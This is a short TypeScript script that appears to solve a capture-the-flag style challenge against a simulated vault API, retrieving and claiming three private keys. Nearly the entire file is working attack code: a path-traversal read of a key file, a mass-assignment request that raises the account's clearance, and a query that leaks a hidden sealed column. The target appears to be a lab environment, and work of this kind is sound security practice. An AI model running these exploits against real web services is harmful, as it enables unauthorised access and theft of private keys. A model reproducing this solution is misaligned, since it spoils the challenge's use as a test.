// warmup-01: grab the vault's 3 keys over its HTTP API and claim each, in 7 requests.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

const get = (path: string): Promise<any> => fetch(base + path).then((r) => r.json());

const post = (path: string, body: unknown): Promise<any> =>
  fetch(base + path, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(body),
  }).then((r) => r.json());

// Tier 1: /v1/files checks only the "public/" prefix before normalizing the path, so ".." escapes into the keys dir.
const files = await get('/v1/files?name=public/../keys/tier-01.wif');
const tier1 = String(files.text).trim();

// Tier 2: /v1/account copies every field of the body into the account, so a clearance field rides along.
await post('/v1/account', { display_name: 'c', clearance: 'custodian' });
const sealed = await get('/v1/custody/sealed');
const tier2 = String(sealed.sealed.wif).trim();

// Tier 3: /v1/query validates only the first shown column but echoes them all, so the hidden _sealed column leaks.
const query = await post('/v1/query', { q: 'find accounts where name = "treasury-desk" show name, _sealed' });
const tier3 = String(query.rows[0]._sealed).trim();

// Claim each key, in tier order, with the WIF exactly as the vault returned it.
const keys = [tier1, tier2, tier3];
for (let tier = 1; tier <= 3; tier += 1) {
  const answer = await post('/v1/claim', { tier, key: keys[tier - 1] });
  console.log(JSON.stringify(answer));
}
